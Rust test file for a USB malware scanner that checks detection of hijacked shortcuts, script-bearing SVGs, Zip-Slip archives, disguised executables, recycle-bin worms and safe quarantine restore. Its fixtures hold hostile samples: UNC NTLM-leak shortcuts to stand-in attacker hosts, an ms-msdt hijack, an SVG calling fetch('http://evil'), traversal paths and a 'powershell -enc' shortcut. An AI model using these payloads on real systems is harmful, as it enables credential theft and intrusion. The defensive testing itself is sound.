//! Comprehensive v3.2.0 Adversarial & Cross-OS Test Suite for `usbat-core`:
//! - Deep Shield v3.2: `.url`/`.scf`/`desktop.ini`/`.webloc`/`.inetloc` UNC/NTLM/protocol hijacks,
//!   MotW-bypass containers & macOS payloads (`.iso`, `.img`, `.vhd`, `.vhdx`, `.chm`, `.scpt`,
//!   `.applescript`, `.workflow`, `.action`), active `.svg` scripts, pure-Rust `.zip` inner malware
//!   & Zip-Slip path traversal with bounded DoS caps.
//! - `$RECYCLE.BIN` / `RECYCLER` worm-trap detection inside `scan_usb` (unsealed & silent for
//!   benign recycle metadata, flagging & cleaning worm executables/scripts/shortcuts).
//! - Safe Quarantine Management: `list_quarantine` & `restore_from_quarantine` with strict
//!   single-segment, no-traversal, no-symlink, and no-overwrite collision safety.
//! - Cross-OS Zero-Admin Removable USB Auto-Discovery (`mount.rs`): Linux `/proc/mounts` parser,
//!   macOS `diskutil info` classifier, `diff_mounted_usbs`, and `resolve_target_usb_path_from`.

use std::fs;
use std::io::{Cursor, Write};
use std::path::PathBuf;

#[cfg(unix)]
use std::os::unix::fs::PermissionsExt;

use tempfile::tempdir;
use usbat_core::model::ErrorCode;
use usbat_core::mount::{
    diff_mounted_usbs, discover_mounted_usbs, is_macos_external_volume_info, is_vault_sealed,
    linux_parent_block_device, parse_linux_proc_mounts, resolve_target_usb_path_from,
    MountedUsbInfo,
};
use usbat_core::shield::{inspect_file_bytes, inspect_filename, ThreatKind, ThreatSeverity};
use usbat_core::vault::{
    clean_usb, ensure_personal_keypair, list_quarantine, restore_from_quarantine,
    safe_copy_from_usb, scan_usb, seal_usb, SafeCopyOptions, ScanVerdict,
};
use usbat_core::{QUARANTINE_DIR_NAME, VAULT_MANIFEST_FILENAME, VAULT_SIG_FILENAME};
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipWriter};

fn build_synthetic_pe() -> Vec<u8> {
    let mut pe = vec![0u8; 0x80];
    pe[0] = b'M';
    pe[1] = b'Z';
    pe[0x3C..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    pe
}

fn build_synthetic_lnk(payload: &[u8]) -> Vec<u8> {
    let mut lnk = Vec::with_capacity(76 + payload.len());
    lnk.extend_from_slice(&[0x4C, 0x00, 0x00, 0x00]);
    lnk.extend_from_slice(&[
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x46,
    ]);
    lnk.resize(76, 0u8);
    lnk.extend_from_slice(payload);
    lnk
}

fn encode_utf16le_with_bom(s: &str) -> Vec<u8> {
    let mut out = vec![0xFF, 0xFE];
    for u in s.encode_utf16() {
        out.extend_from_slice(&u.to_le_bytes());
    }
    out
}

fn build_zip_bytes(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);
        for &(name, data) in entries {
            writer.start_file(name, opts).unwrap();
            writer.write_all(data).unwrap();
        }
        writer.finish().unwrap();
    }
    cursor.into_inner()
}

#[test]
fn detects_url_scf_desktop_ini_webloc_inetloc_unc_and_protocol_hijacks() {
    // 1. .url with UNC IconFile NTLM leak -> Critical
    let url_unc = b"[InternetShortcut]\r\nURL=https://intranet.example/\r\nIconFile=\\\\10.0.0.5\\share\\leak.ico\r\n";
    let f_url_unc = inspect_file_bytes("Link.url", url_unc);
    assert!(f_url_unc.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk
            && f.severity == ThreatSeverity::Critical
            && f.quarantine_recommended
    }));

    // 2. .url with URL=file://host, ms-msdt:, search-ms:, javascript: -> Critical
    for payload in [
        b"[InternetShortcut]\r\nURL=file://192.168.1.99/share/doc.pdf\r\n".as_slice(),
        b"[InternetShortcut]\r\nURL=\\\\evil.local\\share\\run.exe\r\n".as_slice(),
        b"[InternetShortcut]\r\nURL=ms-msdt:/id PCWDiagnostic /skip force\r\n".as_slice(),
        b"[InternetShortcut]\r\nURL=search-ms:query=invoice&crumb=location:\\\\10.1.2.3\\s\r\n"
            .as_slice(),
        b"[InternetShortcut]\r\nURL=javascript:alert(1)\r\n".as_slice(),
    ] {
        let findings = inspect_file_bytes("Trap.url", payload);
        assert!(
            findings.iter().any(|f| {
                f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::Critical
            }),
            "Expected Critical MaliciousShortcutLnk for payload {:?}",
            String::from_utf8_lossy(payload)
        );
    }

    // 3. .url with file:/// local execution -> High
    let url_local = b"[InternetShortcut]\r\nURL=file:///C:/Windows/System32/calc.exe\r\n";
    let f_url_local = inspect_file_bytes("Local.url", url_local);
    assert!(f_url_local.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::High
    }));

    // Benign https .url -> 0 findings
    let benign_url = b"[InternetShortcut]\r\nURL=https://example.com/docs\r\n";
    assert!(inspect_file_bytes("Bookmark.url", benign_url).is_empty());

    // 4. .scf with UNC leak -> Critical; plain .scf -> High
    let scf_unc = b"[Shell]\r\nCommand=2\r\nIconFile=\\\\attacker.test\\share\\x.ico\r\n[Taskbar]\r\nCommand=ToggleDesktop\r\n";
    let f_scf_unc = inspect_file_bytes("ShowDesktop.scf", scf_unc);
    assert!(f_scf_unc.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::Critical
    }));

    let scf_plain = b"[Shell]\r\nCommand=2\r\nIconFile=explorer.exe,3\r\n";
    let f_scf_plain = inspect_file_bytes("Plain.scf", scf_plain);
    assert!(f_scf_plain.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::High
    }));

    // 5. desktop.ini UNC leak (both ASCII and UTF-16LE!) -> Critical; benign desktop.ini -> Clean
    let evil_desktop_ascii = b"[.ShellClassInfo]\r\nIconResource=\\\\10.20.30.40\\leak\\i.ico,0\r\n";
    let f_di_ascii = inspect_file_bytes("Folder/desktop.ini", evil_desktop_ascii);
    assert!(f_di_ascii.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::Critical
    }));

    let evil_desktop_utf16 =
        encode_utf16le_with_bom("[.ShellClassInfo]\r\nIconResource=\\\\10.20.30.40\\leak\\i.ico,0\r\n");
    let f_di_utf16 = inspect_file_bytes("Folder/desktop.ini", &evil_desktop_utf16);
    assert!(f_di_utf16.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::Critical
    }));

    let benign_desktop = b"[.ShellClassInfo]\r\nCLSID={645FF040-5081-101B-9F08-00AA002F954E}\r\n";
    assert!(inspect_file_bytes("Folder/desktop.ini", benign_desktop).is_empty());

    // 6. macOS .webloc & .inetloc hijacks -> caught; benign https .webloc -> Clean
    let evil_webloc = br#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict><key>URL</key><string>file:///System/Applications/Utilities/Terminal.app</string></dict></plist>"#;
    let f_webloc = inspect_file_bytes("OpenMe.webloc", evil_webloc);
    assert!(f_webloc.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::High
    }));

    let evil_inetloc = br#"<plist><dict><key>URL</key><string>javascript:alert(1)</string></dict></plist>"#;
    let f_inetloc = inspect_file_bytes("Trap.inetloc", evil_inetloc);
    assert!(f_inetloc.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk && f.severity == ThreatSeverity::Critical
    }));

    let benign_webloc = br#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict><key>URL</key><string>https://example.org/guide</string></dict></plist>"#;
    assert!(inspect_file_bytes("Safe.webloc", benign_webloc).is_empty());
}

#[test]
fn detects_motw_containers_macos_payloads_and_svg_active_scripts() {
    for ext in [
        "iso",
        "img",
        "vhd",
        "vhdx",
        "chm",
        "scpt",
        "applescript",
        "workflow",
        "action",
    ] {
        let fname = format!("delivery.{}", ext);
        let findings = inspect_filename(&fname);
        assert!(
            findings.iter().any(|f| {
                f.kind == ThreatKind::DangerousScript
                    && f.severity == ThreatSeverity::High
                    && f.quarantine_recommended
            }),
            "Expected High DangerousScript for '{}', got {:?}",
            fname,
            findings
        );
    }

    // Double-extension spoof using MotW container (.pdf.iso)
    let double_ext = inspect_filename("HoaDon.pdf.iso");
    assert!(double_ext.iter().any(|f| {
        f.kind == ThreatKind::DoubleExtensionSpoof && f.severity == ThreatSeverity::Critical
    }));

    // Active SVG payloads
    for (name, body) in [
        (
            "xss1.svg",
            b"<svg xmlns='http://www.w3.org/2000/svg'><SCRIPT>alert(1)</SCRIPT></svg>".as_slice(),
        ),
        (
            "xss2.svg",
            b"<svg xmlns='http://www.w3.org/2000/svg' OnLoad='fetch(\"http://evil\")'></svg>"
                .as_slice(),
        ),
        (
            "xss3.svg",
            b"<svg><image href='x' onerror = 'evil()' /></svg>".as_slice(),
        ),
        (
            "xss4.svg",
            b"<svg><a href='JavaScript:alert(1)'><text>Click</text></a></svg>".as_slice(),
        ),
    ] {
        let findings = inspect_file_bytes(name, body);
        assert!(
            findings.iter().any(|f| {
                f.kind == ThreatKind::DangerousScript
                    && f.severity == ThreatSeverity::High
                    && f.detected_magic.as_deref() == Some("SVG/Script")
                    && f.quarantine_recommended
            }),
            "Expected SVG/Script finding for '{}', got {:?}",
            name,
            findings
        );
    }

    // Benign SVG (including word `download=` which must NOT false-positive on `onload=`)
    let benign_svg =
        b"<svg xmlns='http://www.w3.org/2000/svg' data-download='true'><circle cx='5' cy='5' r='4'/></svg>";
    assert!(inspect_file_bytes("icon.svg", benign_svg).is_empty());
}

#[test]
fn detects_zip_slip_and_inner_zip_malware_while_allowing_clean_zip() {
    // 1. Zip-Slip path traversal (`../`, leading `/`, Windows drive `C:`)
    for bad_entry in [
        "../../etc/cron.d/backdoor",
        "/etc/passwd",
        "C:\\Windows\\System32\\pwn.txt",
    ] {
        let zbytes = build_zip_bytes(&[(bad_entry, b"hello")]);
        let findings = inspect_file_bytes("slip.zip", &zbytes);
        assert!(
            findings.iter().any(|f| {
                f.kind == ThreatKind::ZipBombOrEncrypted
                    && f.severity == ThreatSeverity::Critical
                    && f.detected_magic.as_deref() == Some("ZIP/ZipSlip")
                    && f.quarantine_recommended
            }),
            "Expected Critical Zip-Slip for entry '{}', got {:?}",
            bad_entry,
            findings
        );
    }

    // 2. Disguised PE executable hidden as .pdf inside .zip -> ExecutableBinary (Critical)
    let pe = build_synthetic_pe();
    let zip_disguised_pe = build_zip_bytes(&[("docs/BaoCao.pdf", &pe)]);
    let f_pe = inspect_file_bytes("bundle.zip", &zip_disguised_pe);
    assert!(f_pe.iter().any(|f| {
        f.kind == ThreatKind::ExecutableBinary
            && f.severity == ThreatSeverity::Critical
            && f.quarantine_recommended
    }));

    // 3. Disguised ELF binary inside .zip -> ExecutableBinary (Critical)
    let zip_elf = build_zip_bytes(&[("img/pic.jpg", b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00")]);
    let f_elf = inspect_file_bytes("linux.zip", &zip_elf);
    assert!(f_elf.iter().any(|f| {
        f.kind == ThreatKind::ExecutableBinary && f.severity == ThreatSeverity::Critical
    }));

    // 4. Inner .lnk, dangerous script, BiDi U+202E, and double-extension inside .zip
    let lnk = build_synthetic_lnk(b"cmd.exe /c powershell -enc AAA");
    let zip_lnk = build_zip_bytes(&[("OpenFolder.lnk", &lnk)]);
    assert!(inspect_file_bytes("lnk_pack.zip", &zip_lnk).iter().any(|f| {
        f.kind == ThreatKind::DangerousScript && f.severity == ThreatSeverity::High
    }));

    let zip_bidi = build_zip_bytes(&[("doc\u{202e}fdp.txt", b"spoofed")]);
    assert!(inspect_file_bytes("bidi_pack.zip", &zip_bidi).iter().any(|f| {
        f.kind == ThreatKind::DangerousScript && f.severity == ThreatSeverity::High
    }));

    let zip_double_ext = build_zip_bytes(&[("Invoice.pdf.exe", b"not_even_pe")]);
    assert!(inspect_file_bytes("double_ext.zip", &zip_double_ext)
        .iter()
        .any(|f| {
            f.kind == ThreatKind::ExecutableBinary && f.severity == ThreatSeverity::Critical
        }));

    // 5. Benign .zip with >256 clean entries tests bounded inspection + 0 false positives
    let mut big_entries: Vec<(String, Vec<u8>)> = Vec::new();
    for i in 0..270 {
        big_entries.push((format!("docs/page_{:03}.txt", i), format!("clean {}", i).into_bytes()));
    }
    let refs: Vec<(&str, &[u8])> = big_entries
        .iter()
        .map(|(n, b)| (n.as_str(), b.as_slice()))
        .collect();
    let clean_zip = build_zip_bytes(&refs);
    assert!(inspect_file_bytes("clean_archive.zip", &clean_zip).is_empty());

    // 6. safe_copy_from_usb copies clean .zip and blocks poisoned .zip
    let usb_dir = tempdir().unwrap();
    let dest_dir = tempdir().unwrap();
    fs::write(usb_dir.path().join("clean_archive.zip"), &clean_zip).unwrap();
    fs::write(usb_dir.path().join("poisoned.zip"), &zip_disguised_pe).unwrap();
    let rep =
        safe_copy_from_usb(usb_dir.path(), dest_dir.path(), &SafeCopyOptions::default()).unwrap();
    assert_eq!(rep.copied_count, 1);
    assert_eq!(rep.blocked_count, 1);
    assert!(dest_dir.path().join("clean_archive.zip").exists());
    assert!(!dest_dir.path().join("poisoned.zip").exists());
}

#[test]
fn recycle_bin_worm_trap_ignores_benign_metadata_and_catches_and_cleans_worm_payloads() {
    let key_dir = tempdir().unwrap();
    let usb_dir = tempdir().unwrap();
    let kp = ensure_personal_keypair(Some(key_dir.path())).unwrap();

    // Populate normal user doc + normal Windows $RECYCLE.BIN & legacy RECYCLER metadata
    fs::write(usb_dir.path().join("notes.txt"), b"Tai lieu sach").unwrap();
    let sid_dir = usb_dir.path().join("$RECYCLE.BIN/S-1-5-21-1001");
    fs::create_dir_all(&sid_dir).unwrap();
    fs::write(
        usb_dir.path().join("$RECYCLE.BIN/desktop.ini"),
        b"[.ShellClassInfo]\r\nCLSID={645FF040-5081-101B-9F08-00AA002F954E}\r\n",
    )
    .unwrap();
    fs::write(sid_dir.join("$I12345.txt"), b"deleted metadata").unwrap();
    fs::write(sid_dir.join("$R12345.txt"), b"deleted normal text").unwrap();

    let legacy_rec = usb_dir.path().join("RECYCLER/S-1-5-21-999");
    fs::create_dir_all(&legacy_rec).unwrap();
    fs::write(legacy_rec.join("INFO2"), b"normal recycle index").unwrap();

    // Seal USB -> ONLY user file `notes.txt` is sealed (recycle metadata is excluded!)
    let seal = seal_usb(usb_dir.path(), &kp.signing_key_hex, "USB_TEST", false).unwrap();
    assert!(seal.sealed);
    assert_eq!(seal.files_sealed, 1);

    // Scan sealed USB with normal recycle metadata -> 100% Clean!
    let clean_scan = scan_usb(usb_dir.path(), Some(&kp.verifying_key_hex)).unwrap();
    assert_eq!(clean_scan.verdict, ScanVerdict::Clean);
    assert!(clean_scan.findings.is_empty());

    // Now drop classic USB worms hiding inside $RECYCLE.BIN and RECYCLER:
    //  - disguised PE binary (`$R999.jpg`)
    //  - shortcut worm (`Folder.lnk`)
    //  - VBS dropper (`worm.vbs`)
    fs::write(sid_dir.join("$R999.jpg"), build_synthetic_pe()).unwrap();
    fs::write(
        sid_dir.join("Folder.lnk"),
        build_synthetic_lnk(b"cmd.exe /c wscript worm.vbs"),
    )
    .unwrap();
    fs::write(legacy_rec.join("worm.vbs"), b"CreateObject(\"WScript.Shell\").Run \"evil\"").unwrap();

    let infected_scan = scan_usb(usb_dir.path(), Some(&kp.verifying_key_hex)).unwrap();
    assert_eq!(infected_scan.verdict, ScanVerdict::Infected);
    assert!(infected_scan.findings.iter().any(|f| {
        f.relative_path.contains("$RECYCLE.BIN")
            && f.relative_path.ends_with("$R999.jpg")
            && f.kind == ThreatKind::ExecutableBinary
            && f.severity == ThreatSeverity::Critical
    }));
    assert!(infected_scan.findings.iter().any(|f| {
        f.relative_path.contains("$RECYCLE.BIN")
            && f.relative_path.ends_with("Folder.lnk")
            && f.kind == ThreatKind::MaliciousShortcutLnk
            && f.severity == ThreatSeverity::Critical
    }));
    assert!(infected_scan.findings.iter().any(|f| {
        f.relative_path.contains("RECYCLER")
            && f.relative_path.ends_with("worm.vbs")
            && f.kind == ThreatKind::DangerousScript
            && f.severity == ThreatSeverity::High
    }));

    // clean_usb quarantines all 3 worm payloads and leaves benign recycle metadata + sealed notes.txt clean!
    let cleaned = clean_usb(usb_dir.path(), Some(&kp.verifying_key_hex)).unwrap();
    assert_eq!(cleaned.quarantined_count, 3);
    assert_eq!(cleaned.post_scan_verdict, ScanVerdict::Clean);
    assert!(sid_dir.join("$I12345.txt").exists());
    assert!(!sid_dir.join("$R999.jpg").exists());
    assert!(!sid_dir.join("Folder.lnk").exists());
    assert!(!legacy_rec.join("worm.vbs").exists());
}

#[test]
fn quarantine_list_and_restore_roundtrip_collision_and_security_rejections() {
    let usb_dir = tempdir().unwrap();

    // 1. Missing .usbat_quarantine returns empty list cleanly
    assert!(list_quarantine(usb_dir.path()).unwrap().is_empty());

    // 2. Clean a quarantined threat -> list_quarantine finds flat single-segment entry
    let payload_bytes = b"#!/bin/sh\necho test_quarantine_restore\n";
    fs::write(usb_dir.path().join("script.sh"), payload_bytes).unwrap();
    let cleaned = clean_usb(usb_dir.path(), None).unwrap();
    assert_eq!(cleaned.quarantined_count, 1);

    let items = list_quarantine(usb_dir.path()).unwrap();
    assert_eq!(items.len(), 1);
    let q_item = &items[0];
    assert!(q_item.quarantine_name.ends_with(".quarantined"));
    assert!(!q_item.quarantine_name.contains('/'));
    assert!(!q_item.suggested_restore_name.ends_with(".quarantined"));
    assert_eq!(q_item.size_bytes, payload_bytes.len() as u64);
    assert_eq!(q_item.sha256.len(), 64);

    // 3. Restore to custom relative subdir -> content matches, source removed, Unix mode 0644 (no +x)
    let rep1 = restore_from_quarantine(
        usb_dir.path(),
        &q_item.quarantine_name,
        Some("Recovered/my_script.txt"),
    )
    .unwrap();
    assert_eq!(rep1.restored_to, "Recovered/my_script.txt");
    let restored_abs = usb_dir.path().join("Recovered/my_script.txt");
    assert_eq!(fs::read(&restored_abs).unwrap(), payload_bytes);
    assert!(list_quarantine(usb_dir.path()).unwrap().is_empty());
    #[cfg(unix)]
    {
        let mode = fs::metadata(&restored_abs).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode & 0o111, 0, "Restored file MUST NOT have execute bits");
    }

    // 4. Non-overwrite collision handling: existing `report.txt` MUST NOT be overwritten!
    let q_dir = usb_dir.path().join(QUARANTINE_DIR_NAME);
    fs::create_dir_all(&q_dir).unwrap();
    fs::write(usb_dir.path().join("report.txt"), b"ORIGINAL_PROTECTED").unwrap();
    fs::write(q_dir.join("report.txt.quarantined"), b"RESTORED_COPY_1").unwrap();
    let rep_col1 = restore_from_quarantine(usb_dir.path(), "report.txt.quarantined", None).unwrap();
    assert_eq!(rep_col1.restored_to, "report_restored_1.txt");
    assert_eq!(
        fs::read(usb_dir.path().join("report.txt")).unwrap(),
        b"ORIGINAL_PROTECTED"
    );
    assert_eq!(
        fs::read(usb_dir.path().join("report_restored_1.txt")).unwrap(),
        b"RESTORED_COPY_1"
    );

    // Second collision appends `_restored_2`
    fs::write(q_dir.join("report.txt.quarantined"), b"RESTORED_COPY_2").unwrap();
    let rep_col2 = restore_from_quarantine(usb_dir.path(), "report.txt.quarantined", None).unwrap();
    assert_eq!(rep_col2.restored_to, "report_restored_2.txt");

    // 5. Non-ASCII UTF-8 filename without `.quarantined` suffix does not panic
    fs::write(q_dir.join("báo_cáo_dữ_liệu"), b"utf8_safe").unwrap();
    let listed_utf8 = list_quarantine(usb_dir.path()).unwrap();
    assert!(listed_utf8
        .iter()
        .any(|i| i.quarantine_name == "báo_cáo_dữ_liệu"
            && i.suggested_restore_name == "báo_cáo_dữ_liệu"));

    // 6. Strict path-traversal / multi-segment / absolute / quarantine-target rejections
    fs::write(q_dir.join("sample.quarantined"), b"data").unwrap();
    for bad_qname in [
        "",
        ".",
        "..",
        "../report.txt",
        "sub/sample.quarantined",
        "sub\\sample.quarantined",
        "/etc/passwd",
        "C:sample.quarantined",
        "bad\u{202e}name.quarantined",
    ] {
        let err = restore_from_quarantine(usb_dir.path(), bad_qname, None)
            .expect_err(&format!("Expected invalid quarantine_name '{}' to fail", bad_qname));
        assert_eq!(err.code, ErrorCode::Err02InvalidInput);
    }

    for bad_dest in [
        "",
        "../escape.txt",
        "sub/../../escape.txt",
        "/tmp/escape.txt",
        "C:\\Windows\\escape.txt",
        ".usbat_quarantine/loop.txt",
        ".usbat_quarantine",
        "usbat-vault.json",
        "bad\u{202e}dest.txt",
    ] {
        let err = restore_from_quarantine(usb_dir.path(), "sample.quarantined", Some(bad_dest))
            .expect_err(&format!("Expected invalid dest_rel '{}' to fail", bad_dest));
        assert_eq!(err.code, ErrorCode::Err02InvalidInput);
    }

    // Subdirectory inside .usbat_quarantine is skipped (strictly non-recursive)
    fs::create_dir_all(q_dir.join("nested_dir")).unwrap();
    fs::write(q_dir.join("nested_dir/hidden.quarantined"), b"nested").unwrap();
    let listed_flat = list_quarantine(usb_dir.path()).unwrap();
    assert!(!listed_flat
        .iter()
        .any(|i| i.quarantine_name.contains("hidden")));

    // 7. Unix symlink rejection tests (source symlink, parent dir symlink, destination symlink, quarantine dir symlink)
    #[cfg(unix)]
    {
        let external_dir = tempdir().unwrap();
        let external_file = external_dir.path().join("host_secret.txt");
        fs::write(&external_file, b"HOST_SECRET").unwrap();

        // Source symlink inside .usbat_quarantine -> skipped in list_quarantine & rejected in restore
        std::os::unix::fs::symlink(&external_file, q_dir.join("evil_link.quarantined")).unwrap();
        let listed_after_link = list_quarantine(usb_dir.path()).unwrap();
        assert!(!listed_after_link
            .iter()
            .any(|i| i.quarantine_name == "evil_link.quarantined"));
        let err_src_link =
            restore_from_quarantine(usb_dir.path(), "evil_link.quarantined", None).unwrap_err();
        assert_eq!(err_src_link.code, ErrorCode::Err02InvalidInput);

        // Parent dir symlink under mount_path -> rejected
        std::os::unix::fs::symlink(external_dir.path(), usb_dir.path().join("escape_dir")).unwrap();
        let err_dir_link = restore_from_quarantine(
            usb_dir.path(),
            "sample.quarantined",
            Some("escape_dir/pwn.txt"),
        )
        .unwrap_err();
        assert_eq!(err_dir_link.code, ErrorCode::Err02InvalidInput);

        // Destination file symlink -> rejected
        std::os::unix::fs::symlink(&external_file, usb_dir.path().join("target_link.txt")).unwrap();
        let err_dst_link = restore_from_quarantine(
            usb_dir.path(),
            "sample.quarantined",
            Some("target_link.txt"),
        )
        .unwrap_err();
        assert_eq!(err_dst_link.code, ErrorCode::Err02InvalidInput);
        assert_eq!(fs::read(&external_file).unwrap(), b"HOST_SECRET");

        // Symlink .usbat_quarantine directory itself -> rejected
        let usb_symlink_q = tempdir().unwrap();
        std::os::unix::fs::symlink(
            external_dir.path(),
            usb_symlink_q.path().join(QUARANTINE_DIR_NAME),
        )
        .unwrap();
        assert!(list_quarantine(usb_symlink_q.path()).is_err());
        assert!(restore_from_quarantine(usb_symlink_q.path(), "host_secret.txt", None).is_err());
    }
}

#[test]
fn mount_linux_macos_parsers_diff_and_resolve_work_accurately() {
    // 1. Linux `/proc/mounts` parser
    let proc_sample = "\
sysfs /sys sysfs rw,nosuid,nodev,noexec,relatime 0 0
proc /proc proc rw,nosuid,nodev,noexec,relatime 0 0
/dev/nvme0n1p2 / ext4 rw,relatime 0 0
/dev/nvme0n1p1 /boot/efi vfat rw,relatime 0 0
/dev/nvme0n1p3 /home ext4 rw,relatime 0 0
tmpfs /run/user/1000 tmpfs rw,nosuid,nodev 0 0
/dev/loop0 /snap/core22/100 squashfs ro,nodev 0 0
cgroup2 /sys/fs/cgroup cgroup2 rw,nosuid 0 0
overlay /var/lib/docker/overlay2 overlay rw 0 0
/dev/sdb1 /media/alice/MY\\040USB\\040DRIVE exfat rw,nosuid,nodev 0 0
/dev/sdc1 /run/media/alice/WORK_USB vfat rw,nosuid,nodev 0 0
";
    let parsed = parse_linux_proc_mounts(proc_sample);
    assert_eq!(parsed.len(), 2);
    assert_eq!(parsed[0].device, "/dev/sdb1");
    assert_eq!(parsed[0].mount_point, "/media/alice/MY USB DRIVE");
    assert_eq!(parsed[0].filesystem, "exfat");
    assert_eq!(parsed[1].device, "/dev/sdc1");
    assert_eq!(parsed[1].mount_point, "/run/media/alice/WORK_USB");
    assert_eq!(parsed[1].filesystem, "vfat");

    // Parent block device extraction
    assert_eq!(linux_parent_block_device("/dev/sdb1").as_deref(), Some("sdb"));
    assert_eq!(linux_parent_block_device("/dev/sdc").as_deref(), Some("sdc"));
    assert_eq!(
        linux_parent_block_device("/dev/mmcblk0p1").as_deref(),
        Some("mmcblk0")
    );
    assert_eq!(
        linux_parent_block_device("/dev/nvme1n1p2").as_deref(),
        Some("nvme1n1")
    );
    assert_eq!(linux_parent_block_device("/tmp/notdev"), None);

    // 2. macOS `diskutil info` classifier
    let mac_usb_removable = "\
   Device Identifier:         disk4s1
   Volume Name:               MYUSB
   File System Personality:   ExFAT
   Protocol:                  USB
   Device Location:           External
   Removable Media:           Removable
   Virtual:                   No
";
    assert!(is_macos_external_volume_info(mac_usb_removable));

    let mac_usb_ssd_fixed = "\
   Protocol:                  USB
   Device Location:           External
   Removable Media:           Fixed
";
    assert!(is_macos_external_volume_info(mac_usb_ssd_fixed));

    let mac_internal = "\
   Volume Name:               Macintosh HD
   Protocol:                  Apple Fabric
   Device Location:           Internal
   Removable Media:           Fixed
   Virtual:                   No
";
    assert!(!is_macos_external_volume_info(mac_internal));

    let mac_dmg = "\
   Volume Name:               Installer
   Protocol:                  Disk Image
   Device Location:           External
   Virtual:                   Yes
";
    assert!(!is_macos_external_volume_info(mac_dmg));
    assert!(!is_macos_external_volume_info(""));

    // 3. diff_mounted_usbs with Windows/Unix path normalization
    let u_e = MountedUsbInfo {
        mount_path: "E:\\".to_string(),
        label: "USB_E".to_string(),
        filesystem: "exFAT".to_string(),
        total_bytes: Some(16_000_000_000),
        free_bytes: Some(12_000_000_000),
        removable: true,
        sealed: false,
        platform: "windows".to_string(),
    };
    let u_e_alt = MountedUsbInfo {
        mount_path: "e:/".to_string(),
        ..u_e.clone()
    };
    let u_f = MountedUsbInfo {
        mount_path: "F:\\".to_string(),
        label: "USB_F".to_string(),
        filesystem: "NTFS".to_string(),
        total_bytes: Some(32_000_000_000),
        free_bytes: Some(30_000_000_000),
        removable: true,
        sealed: true,
        platform: "windows".to_string(),
    };
    let u_mac = MountedUsbInfo {
        mount_path: "/Volumes/BACKUP".to_string(),
        label: "BACKUP".to_string(),
        filesystem: "ExFAT".to_string(),
        total_bytes: None,
        free_bytes: None,
        removable: true,
        sealed: false,
        platform: "macos".to_string(),
    };

    let diff = diff_mounted_usbs(&[u_e.clone(), u_mac.clone()], &[u_e_alt, u_f.clone()]);
    assert_eq!(diff.added, vec![u_f.clone()]);
    assert_eq!(diff.removed, vec![u_mac]);

    // 4. resolve_target_usb_path_from (explicit, 0, 1, 2 USBs)
    assert_eq!(
        resolve_target_usb_path_from(Some(PathBuf::from("/custom/usb")), &[]).unwrap(),
        PathBuf::from("/custom/usb")
    );
    assert!(resolve_target_usb_path_from(Some(PathBuf::new()), std::slice::from_ref(&u_e)).is_err());
    assert!(resolve_target_usb_path_from(None, &[]).is_err());
    assert_eq!(
        resolve_target_usb_path_from(None, std::slice::from_ref(&u_e)).unwrap(),
        PathBuf::from("E:\\")
    );
    let multi_err = resolve_target_usb_path_from(None, &[u_e, u_f]).unwrap_err();
    assert!(multi_err.contains("E:\\") && multi_err.contains("F:\\"));

    // 5. is_vault_sealed helper & live discover_mounted_usbs smoke check (never returns "/")
    let mock_mount = tempdir().unwrap();
    assert!(!is_vault_sealed(mock_mount.path()));
    fs::write(mock_mount.path().join(VAULT_MANIFEST_FILENAME), b"{}").unwrap();
    assert!(!is_vault_sealed(mock_mount.path()));
    fs::write(mock_mount.path().join(VAULT_SIG_FILENAME), b"sig").unwrap();
    assert!(is_vault_sealed(mock_mount.path()));

    let live = discover_mounted_usbs();
    assert!(!live.iter().any(|u| u.mount_path == "/"));
}
